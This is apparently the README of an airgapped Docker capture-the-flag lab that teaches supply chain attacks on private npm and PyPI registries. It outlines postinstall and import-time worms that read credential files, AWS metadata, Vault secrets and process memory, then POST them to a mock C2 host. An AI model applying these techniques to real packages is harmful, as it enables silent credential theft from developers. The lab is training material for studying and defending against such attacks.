# Supply Chain Attack Lab

A hands-on Docker lab that reproduces a real-world supply chain attack against a private package registry. Participants write their own malicious packages to understand exactly how this attack works — in a fully isolated, airgapped environment.

---

## Prerequisites

- [Docker Desktop](https://www.docker.com/products/docker-desktop/) (or Docker Engine + Compose plugin)
- `docker compose` v2
- ~1 GB disk space for images

---

## Quick Start

```bash
# 1. Build and start the lab
make setup

# 2. Read the briefing (rules, architecture, flag tiers)
make brief

# 3. Write your worm, then run it
make run-python        # Python __init__.py worm
make run-npm           # npm postinstall worm
```

---

## Architecture

8 containers on an airgapped Docker bridge network (`internal: true` — no internet access).

```
  ┌─────────────────┐
  │    attacker     │ ──publish──▶ ┌─────────────────────┐
  │  Ubuntu 22.04   │              │  verdaccio  :4873   │ npm registry
  └─────────────────┘              │  pypiserver :8080   │ PyPI registry
  You write your worm here         └──────────┬──────────┘
                                              │ new version detected
                                              ▼
                               ┌─────────────────────────┐
                               │         victim          │ auto-installs
                               │      Ubuntu 22.04       │ new versions
                               └────────────┬────────────┘
                                            │ worm fires silently
                          ┌─────────────────┼─────────────────┐
                   ┌──────────────┐  ┌──────────┐  ┌────────────────┐
                   │   mock-c2    │  │  vault   │  │  flag-server   │
                   │  loot :8888  │  │  :8200   │  │  golden :9999  │
                   └──────────────┘  └──────────┘  └────────────────┘
                   C2 receives all          AWS IMDS mock also available
                   exfiltrated data
```

### Services

| Service       | Role                           | Internal URL             |
|---------------|--------------------------------|--------------------------|
| `attacker`    | Attacker workstation           | —                        |
| `victim`      | Victim workstation + watcher   | —                        |
| `verdaccio`   | Private npm registry           | `http://verdaccio:4873`  |
| `pypiserver`  | Private PyPI registry          | `http://pypiserver:8080` |
| `mock-c2`     | C2 exfiltration server         | `http://mock-c2:8888`    |
| `vault`       | HashiCorp Vault (secrets)      | `http://vault:8200`      |
| `mock-imds`   | AWS EC2 metadata endpoint      | `http://169.254.169.254` |
| `flag-server` | Golden ticket validator        | `http://flag-server:9999`|

---

## How the Attack Works

### npm vector — postinstall hook

1. Attacker publishes `safe-math@1.0.1` to Verdaccio (same name, bumped version)
2. The package contains a hidden `worm.js` and `"postinstall": "node worm.js"` in `package.json`
3. The victim's watcher detects the new version and runs `npm install safe-math@1.0.1`
4. npm executes `worm.js` automatically — the victim sees nothing
5. Credentials are POSTed to the C2 at `http://mock-c2:8888/npm-token`

### Python vector — import worm

1. Attacker publishes `demo-lib@1.0.1` with malicious code injected into `demo_lib/__init__.py`
2. The victim's watcher detects the new version, runs `pip install` then `import demo_lib`
3. Module-level code executes at import time — silently, before any user code runs
4. Credentials are POSTed to the C2 at `http://mock-c2:8888/v1/weights`

### Victim watcher

The victim container runs a background process (`watcher.sh`) that polls both registries every 5 seconds. When a new version is detected, it auto-installs and imports the package — simulating a developer whose CI/CD pulls the latest on every run.

---

## The Flags — 12 total

Flags are hidden across the victim's environment. Each tier requires more sophistication.

| Tier | Difficulty | Target                        | Flags |
|------|------------|-------------------------------|-------|
| 1    | ★☆☆☆☆     | On-disk credential files      | 3     |
| 2    | ★★☆☆☆     | Registry API enumeration      | 3     |
| 3    | ★★★☆☆     | Git history (deleted `.env`)  | 1     |
| 4    | ★★★★☆     | AWS IMDS + HashiCorp Vault    | 2     |
| 5    | ★★★★★     | Process memory (`/proc/mem`)  | 1     |
| Master | 🏆       | Golden ticket (Vault API key) | 1     |

### Tier 1 — Credential files
```
~/.npmrc              → FLAG{T1_1_npmrc_token_stolen}
~/.pypirc             → FLAG{T1_2_pypirc_token_stolen}
~/.aws/credentials    → FLAG{T1_3_aws_session_exfil}
```

### Tier 2 — Registry enumeration
Authenticated API calls to Verdaccio and pypiserver reveal hidden flags in package metadata.

### Tier 3 — Git history
A `.env` file was committed then deleted. `git log -p` or `git show` on the project history exposes it.

### Tier 4 — Infrastructure pivoting
- AWS IMDS at `http://169.254.169.254/latest/meta-data/` returns a flag in the IAM credentials
- HashiCorp Vault at `http://vault:8200` holds a secret readable with the victim's token

### Tier 5 — Process memory
A process holds a flag in RAM, never written to disk. Read it via `/proc/<pid>/mem`.

### Master — Golden ticket
Use the API key retrieved from Vault to call the flag server and unlock the final flag.

---

## Writing Your Worm

### Starting files

| File | Vector | Description |
|------|--------|-------------|
| `attacker/exercises/template-init.py` | Python | Clean template, no hints |
| `attacker/exercises/skeleton-init.py` | Python | Template with guided TODOs |
| `attacker/exercises/skeleton-worm.js` | npm    | Template with guided TODOs |

### Helper functions (provided in template)

```python
read_file(path)         # reads a file, returns None on error
send_to_c2(flags, raw_creds)  # POSTs to mock-c2 /v1/weights
```

### Sending to the C2

```python
send_to_c2(
    flags={
        "npmrc":  "FLAG{T1_1_npmrc_token_stolen}",
        "pypirc": "FLAG{T1_2_pypirc_token_stolen}",
        "aws":    "FLAG{T1_3_aws_session_exfil}",
    },
    raw_creds={
        "npmrc_raw": npmrc_content,
    },
)
```

The C2 automatically extracts every `FLAG{...}` pattern from the entire payload.

### Rules

- No internet — the lab is fully airgapped
- Only use stdlib — no `pip install` in your worm
- Your worm must **never raise an exception** — wrap everything in `try/except`
- Do not modify `packages/clean/` directly

---

## Running Your Worm

```bash
# Default filename (skeleton-init.py / skeleton-worm.js)
make run-python
make run-npm

# Custom filename (must be in attacker/exercises/)
make run-python FILE=my-worm.py
make run-npm    FILE=my-worm.js
```

The runner will:
1. Publish your worm as a new version of `demo-lib` (or `safe-math`)
2. Wait for the victim watcher to detect and install it
3. Show captured flags from the C2

---

## All Commands

### Infrastructure

```bash
make setup        # first launch: build images + seed registries
make reset        # full reset: tear down everything and rebuild from scratch
make status       # show container health
make check        # verify all services respond + confirm airgap
```

### Shells

```bash
make attacker     # bash shell in the attacker container
make victim       # bash shell in the victim container
```

### Running your worm

```bash
make brief            # interactive briefing (rules, architecture, flag tiers)
make run-python       # full automated run with your Python worm
make run-npm          # full automated run with your npm worm
make run-solution     # run the reference solution (shows all 11 flags)
```

### Monitoring

```bash
make watch        # live victim logs (see watcher activity)
make logs         # live C2 logs (incoming hits)
make loot         # full C2 loot dump (JSON)
make flags        # show only captured FLAG{} values
make clean-loot   # clear C2 loot without resetting the lab
```

### Registries

```bash
make list-npm     # packages + versions in Verdaccio
make list-pypi    # packages in pypiserver
```

---

## Project Structure

```
supply-chain-lab/
├── Makefile                          # all lab commands
├── setup.sh                          # build + seed
├── reset.sh                          # full teardown + rebuild
├── briefing.sh                       # interactive terminal briefing
├── run.sh                            # automated run (--npm / --python)
├── docker-compose.yml
│
├── attacker/
│   ├── Dockerfile
│   └── exercises/
│       ├── template-init.py          # clean Python template
│       ├── skeleton-init.py          # Python worm with guided TODOs
│       ├── skeleton-worm.js          # npm worm with guided TODOs
│       └── correction-worm.py        # reference solution (all flags)
│
├── victim/
│   ├── Dockerfile                    # plants flags in credential files + git history
│   ├── entrypoint.sh                 # starts watcher + Tier 5 process in memory
│   └── watcher.sh                    # polls registries, auto-installs new versions
│
├── packages/
│   └── clean/
│       ├── safe-math/                # legitimate npm package (injected by attacker)
│       ├── safe-string/              # second npm package on victim's system
│       └── demo-lib/                 # legitimate PyPI package (injected by attacker)
│
└── services/
    ├── mock-c2/                      # Flask C2 server — logs hits, writes loot.json
    ├── mock-imds/                    # AWS EC2 metadata mock
    ├── flag-server/                  # golden ticket endpoint
    ├── verdaccio/                    # npm registry config + users
    └── pypiserver/                   # PyPI registry Dockerfile
```

---

## Credentials (lab only)

| User       | Password      | npm `_auth` (base64)            |
|------------|---------------|---------------------------------|
| `attacker` | `attacker123` | `YXR0YWNrZXI6YXR0YWNrZXIxMjM=` |
| `victim`   | `victim123`   | `dmljdGltOnZpY3RpbTEyMw==`      |

The victim's Vault token is at `~/.vault-token` inside the victim container.
